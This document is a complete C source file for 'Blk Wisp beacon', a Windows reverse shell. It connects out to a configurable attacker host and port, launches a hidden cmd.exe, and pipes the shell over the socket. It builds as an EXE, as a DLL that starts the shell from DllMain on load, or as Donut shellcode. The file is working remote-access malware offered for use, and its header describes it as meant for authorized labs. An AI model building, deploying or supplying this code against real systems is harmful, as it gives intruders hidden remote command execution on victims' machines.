/*
 * Blk Wisp beacon
 *
 * Tiny stageless reverse shell for authorized labs:
 *   connect to LHOST:LPORT -> hidden SHELL_CMD (default cmd.exe) -> socket as stdin/stdout/stderr
 * Plain TCP, so Penelope / nc / ncat can catch it.
 *
 * Built by blk-wisp as an EXE, DLL, or Donut shellcode.
 *
 * Compile-time knobs:
 *   LHOST, LPORT            callback address/port
 *   SHELL_CMD               child process to start (default "cmd.exe")
 *   WISP_VISIBLE            omit SW_HIDE / CREATE_NO_WINDOW so the child window is visible
 *   DEBUG_BEACON            enable file logging + socket status messages
 *   LOG_PATH                log file path when DEBUG_BEACON is set
 *                           (default: %TEMP%\blk-wisp.log)
 *   WISP_QUICK_EXIT_MS      quick-exit threshold in ms (default 1500)
 */
#define _WIN32_WINNT 0x0601
#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <stdarg.h>
#include <stdio.h>
#include <string.h>

#ifndef LHOST
#define LHOST "127.0.0.1"
#endif
#ifndef LPORT
#define LPORT 4444
#endif
#ifndef SHELL_CMD
#define SHELL_CMD "cmd.exe"
#endif
#ifndef WISP_QUICK_EXIT_MS
#define WISP_QUICK_EXIT_MS 1500
#endif

#define WISP_MAX_ATTEMPTS 5
#define WISP_RETRY_MS     2000
#define WISP_DRAIN_MS     2000

#ifdef DEBUG_BEACON
#ifndef LOG_PATH
#define LOG_PATH ""
#endif

static void wisp_log(const char *fmt, ...) {
    char msg[512];
    char path[MAX_PATH];
    char tmp[MAX_PATH];
    DWORD n;
    FILE *fp;
    va_list ap;

    va_start(ap, fmt);
    vsnprintf(msg, sizeof(msg), fmt, ap);
    va_end(ap);

    path[0] = '\0';
    if (LOG_PATH[0] != '\0') {
        snprintf(path, sizeof(path), "%s", LOG_PATH);
    }
    fp = (path[0] != '\0') ? fopen(path, "a") : NULL;
    if (fp == NULL) {
        n = GetTempPathA(sizeof(tmp), tmp);
        if (n > 0 && n < sizeof(tmp)) {
            snprintf(path, sizeof(path), "%sblk-wisp.log", tmp);
            fp = fopen(path, "a");
        }
    }
    if (fp == NULL) {
        fp = fopen("C:\\Windows\\Tasks\\blk-wisp.log", "a");
    }
    if (fp == NULL) {
        fp = fopen("blk-wisp.log", "a");
    }
    if (fp == NULL) {
        return;
    }
    fprintf(fp, "[%lu] %s\n", (unsigned long)GetCurrentProcessId(), msg);
    fclose(fp);
}
#else
#define wisp_log(...) ((void)0)
#endif

static int wisp_send_all(SOCKET s, const char *buf, int len) {
    int sent = 0;

    while (sent < len) {
        int n = send(s, buf + sent, len - sent, 0);
        if (n <= 0) {
            return 0;
        }
        sent += n;
    }
    return 1;
}

static void wisp_send_text(SOCKET s, const char *text) {
    wisp_send_all(s, text, (int)strlen(text));
}

typedef struct _WISP_RELAY {
    SOCKET sock;
    HANDLE pipe;
} WISP_RELAY;

/* client -> child stdin */
static DWORD WINAPI wisp_sock_to_pipe(LPVOID arg) {
    WISP_RELAY *ctx = (WISP_RELAY *)arg;
    char buf[4096];
    int n;

    while ((n = recv(ctx->sock, buf, (int)sizeof(buf), 0)) > 0) {
        int off = 0;
        while (off < n) {
            DWORD wrote = 0;
            if (!WriteFile(ctx->pipe, buf + off, (DWORD)(n - off), &wrote, NULL) ||
                wrote == 0) {
                goto done;
            }
            off += (int)wrote;
        }
    }
done:
    CloseHandle(ctx->pipe);
    ctx->pipe = NULL;
    return 0;
}

/* child stdout/stderr -> client */
static DWORD WINAPI wisp_pipe_to_sock(LPVOID arg) {
    WISP_RELAY *ctx = (WISP_RELAY *)arg;
    char buf[4096];
    DWORD nread = 0;

    while (ReadFile(ctx->pipe, buf, (DWORD)sizeof(buf), &nread, NULL) && nread > 0) {
        if (!wisp_send_all(ctx->sock, buf, (int)nread)) {
            break;
        }
    }
    CloseHandle(ctx->pipe);
    ctx->pipe = NULL;
    return 0;
}

static void port_to_str(int port, char *buf) {
    char tmp[8];
    int i = 0, j = 0;

    if (port <= 0) {
        buf[0] = '0';
        buf[1] = 0;
        return;
    }
    while (port > 0 && i < (int)sizeof(tmp)) {
        tmp[i++] = (char)('0' + (port % 10));
        port /= 10;
    }
    while (i > 0) {
        buf[j++] = tmp[--i];
    }
    buf[j] = 0;
}

static SOCKET wisp_connect(void) {
    WSADATA wsa;
    struct addrinfo hints, *res = NULL, *p = NULL;
    char port[8];
    SOCKET s = INVALID_SOCKET;
    int attempt;
    int gai;

    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        wisp_log("WSAStartup failed: error %d", WSAGetLastError());
        return INVALID_SOCKET;
    }

    port_to_str(LPORT, port);
    ZeroMemory(&hints, sizeof(hints));
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    hints.ai_protocol = IPPROTO_TCP;

    for (attempt = 0; attempt < WISP_MAX_ATTEMPTS; ++attempt) {
        wisp_log("connect attempt %d/%d to %s:%s",
                 attempt + 1, WISP_MAX_ATTEMPTS, LHOST, port);
        res = NULL;
        gai = getaddrinfo(LHOST, port, &hints, &res);
        if (gai == 0) {
            for (p = res; p != NULL; p = p->ai_next) {
                s = socket(p->ai_family, p->ai_socktype, p->ai_protocol);
                if (s == INVALID_SOCKET) {
                    wisp_log("socket() failed: error %d", WSAGetLastError());
                    continue;
                }
                if (connect(s, p->ai_addr, (int)p->ai_addrlen) == 0) {
                    wisp_log("connected to %s:%s", LHOST, port);
                    freeaddrinfo(res);
                    return s;
                }
                wisp_log("connect() failed: error %d", WSAGetLastError());
                closesocket(s);
                s = INVALID_SOCKET;
            }
            freeaddrinfo(res);
        } else {
            wisp_log("getaddrinfo(%s) failed: error %d", LHOST, gai);
        }
        if (attempt + 1 < WISP_MAX_ATTEMPTS) {
            Sleep(WISP_RETRY_MS);
        }
    }

    WSACleanup();
    return INVALID_SOCKET;
}

static void wisp_shell(SOCKET s) {
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    SECURITY_ATTRIBUTES sa;
    HANDLE in_r = NULL, in_w = NULL, out_r = NULL, out_w = NULL;
    HANDLE c2s_thread = NULL, s2c_thread = NULL;
    WISP_RELAY c2s_ctx, s2c_ctx;
    char cmdline[512];
    char msg[768];
    DWORD waitrc;
    DWORD exitcode = 0;
    DWORD elapsed = 0;
    DWORD t0;
    DWORD create_flags = 0;
    DWORD err;
    int quick_exit = 0;

    snprintf(cmdline, sizeof(cmdline), "%s", SHELL_CMD);
    wisp_log("launching child process (pipe relay): %s", cmdline);

    ZeroMemory(&sa, sizeof(sa));
    sa.nLength = sizeof(sa);
    sa.bInheritHandle = TRUE;
    if (!CreatePipe(&in_r, &in_w, &sa, 0) ||
        !CreatePipe(&out_r, &out_w, &sa, 0)) {
        err = GetLastError();
        wisp_log("CreatePipe failed: error %lu", (unsigned long)err);
        snprintf(msg, sizeof(msg),
                 "\r\nBLK-WISP: CreatePipe failed, error %lu (0x%lX)\r\n",
                 (unsigned long)err, (unsigned long)err);
        wisp_send_text(s, msg);
        goto cleanup;
    }

    /* Only the child ends are inherited; keep the relay ends private. */
    SetHandleInformation(in_w, HANDLE_FLAG_INHERIT, 0);
    SetHandleInformation(out_r, HANDLE_FLAG_INHERIT, 0);
    SetHandleInformation((HANDLE)s, HANDLE_FLAG_INHERIT, 0);

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdInput = in_r;
    si.hStdOutput = out_w;
    si.hStdError = out_w;
#ifndef WISP_VISIBLE
    si.dwFlags |= STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    create_flags = CREATE_NO_WINDOW;
#endif

    ZeroMemory(&pi, sizeof(pi));
    t0 = GetTickCount();
    if (!CreateProcessA(NULL, cmdline, NULL, NULL, TRUE,
                        create_flags, NULL, NULL, &si, &pi)) {
        err = GetLastError();
        wisp_log("CreateProcessA(%s) failed: error %lu (0x%lX)",
                 cmdline, (unsigned long)err, (unsigned long)err);
        snprintf(msg, sizeof(msg),
                 "\r\nBLK-WISP: CreateProcessA failed for '%s', error %lu (0x%lX)\r\n",
                 cmdline, (unsigned long)err, (unsigned long)err);
        wisp_send_text(s, msg);
        goto cleanup;
    }

    /* The child owns these ends now. */
    CloseHandle(in_r); in_r = NULL;
    CloseHandle(out_w); out_w = NULL;

    wisp_log("CreateProcessA ok: pid=%lu tid=%lu",
             (unsigned long)pi.dwProcessId, (unsigned long)pi.dwThreadId);
#ifdef DEBUG_BEACON
    snprintf(msg, sizeof(msg), "\r\nBLK-WISP: started %s pid=%lu\r\n",
             cmdline, (unsigned long)pi.dwProcessId);
    wisp_send_text(s, msg);
#endif

    c2s_ctx.sock = s;
    c2s_ctx.pipe = in_w;
    in_w = NULL;
    s2c_ctx.sock = s;
    s2c_ctx.pipe = out_r;
    out_r = NULL;

    c2s_thread = CreateThread(NULL, 0, wisp_sock_to_pipe, &c2s_ctx, 0, NULL);
    if (c2s_thread == NULL) {
        err = GetLastError();
        wisp_log("CreateThread(sock->pipe) failed: error %lu", (unsigned long)err);
        if (c2s_ctx.pipe) {
            CloseHandle(c2s_ctx.pipe);
            c2s_ctx.pipe = NULL;
        }
    }
    s2c_thread = CreateThread(NULL, 0, wisp_pipe_to_sock, &s2c_ctx, 0, NULL);
    if (s2c_thread == NULL) {
        err = GetLastError();
        wisp_log("CreateThread(pipe->sock) failed: error %lu", (unsigned long)err);
        if (s2c_ctx.pipe) {
            CloseHandle(s2c_ctx.pipe);
            s2c_ctx.pipe = NULL;
        }
    }

    waitrc = WaitForSingleObject(pi.hProcess, WISP_QUICK_EXIT_MS);
    if (waitrc == WAIT_OBJECT_0) {
        elapsed = GetTickCount() - t0;
        GetExitCodeProcess(pi.hProcess, &exitcode);
        quick_exit = 1;
        wisp_log("child pid=%lu exited quickly (elapsed %lu ms): exit code %lu (0x%lX)",
                 (unsigned long)pi.dwProcessId, (unsigned long)elapsed,
                 (unsigned long)exitcode, (unsigned long)exitcode);
    } else if (waitrc == WAIT_TIMEOUT) {
        wisp_log("child pid=%lu still running after %d ms; waiting for exit",
                 (unsigned long)pi.dwProcessId, WISP_QUICK_EXIT_MS);
        waitrc = WaitForSingleObject(pi.hProcess, INFINITE);
        if (waitrc == WAIT_OBJECT_0) {
            elapsed = GetTickCount() - t0;
            GetExitCodeProcess(pi.hProcess, &exitcode);
            wisp_log("child pid=%lu exited after %lu ms: exit code %lu (0x%lX)",
                     (unsigned long)pi.dwProcessId, (unsigned long)elapsed,
                     (unsigned long)exitcode, (unsigned long)exitcode);
        } else {
            wisp_log("WaitForSingleObject(INFINITE) failed: rc=%lu error=%lu",
                     (unsigned long)waitrc, (unsigned long)GetLastError());
        }
    } else {
        wisp_log("WaitForSingleObject failed: rc=%lu error=%lu",
                 (unsigned long)waitrc, (unsigned long)GetLastError());
    }

    /* Drain child output, then stop the output relay before sending status. */
    if (s2c_thread != NULL) {
        if (WaitForSingleObject(s2c_thread, WISP_DRAIN_MS) == WAIT_TIMEOUT) {
            CancelSynchronousIo(s2c_thread);
            WaitForSingleObject(s2c_thread, WISP_DRAIN_MS);
        }
    }

    if (quick_exit) {
        snprintf(msg, sizeof(msg),
                 "\r\nBLK-WISP: shell process exited quickly (elapsed %lu ms), exit code %lu (0x%lX)\r\n",
                 (unsigned long)elapsed, (unsigned long)exitcode, (unsigned long)exitcode);
        wisp_send_text(s, msg);
    }

    shutdown(s, SD_BOTH);
    if (c2s_thread != NULL) {
        if (WaitForSingleObject(c2s_thread, WISP_DRAIN_MS) == WAIT_TIMEOUT) {
            CancelSynchronousIo(c2s_thread);
            WaitForSingleObject(c2s_thread, WISP_DRAIN_MS);
        }
    }

    if (s2c_thread != NULL) CloseHandle(s2c_thread);
    if (c2s_thread != NULL) CloseHandle(c2s_thread);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);

cleanup:
    if (in_r) CloseHandle(in_r);
    if (in_w) CloseHandle(in_w);
    if (out_r) CloseHandle(out_r);
    if (out_w) CloseHandle(out_w);
}

static void wisp_run(void) {
    SOCKET s;

    wisp_log("beacon start: lhost=%s lport=%d shell=%s", LHOST, LPORT, SHELL_CMD);

    s = wisp_connect();
    if (s == INVALID_SOCKET) {
        wisp_log("all connect attempts failed");
        return;
    }
#ifdef DEBUG_BEACON
    {
        char hello[256];
        snprintf(hello, sizeof(hello),
                 "\r\nBLK-WISP: connected (debug), launching %s\r\n", SHELL_CMD);
        wisp_send_text(s, hello);
    }
#endif
    wisp_shell(s);
    closesocket(s);
    WSACleanup();
    wisp_log("beacon exiting");
}

#ifdef WISP_DLL

static DWORD WINAPI wisp_thread(LPVOID param) {
    (void)param;
    wisp_run();
    return 0;
}

BOOL WINAPI DllMain(HINSTANCE hInst, DWORD reason, LPVOID reserved) {
    HANDLE t;

    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hInst);
        t = CreateThread(NULL, 0, wisp_thread, NULL, 0, NULL);
        if (t != NULL) {
            CloseHandle(t);
        }
    }
    return TRUE;
}

#else

int WINAPI WinMain(HINSTANCE hInst, HINSTANCE hPrev, LPSTR lpCmd, int nShow) {
    (void)hInst;
    (void)hPrev;
    (void)lpCmd;
    (void)nShow;
    wisp_run();
    return 0;
}

#endif
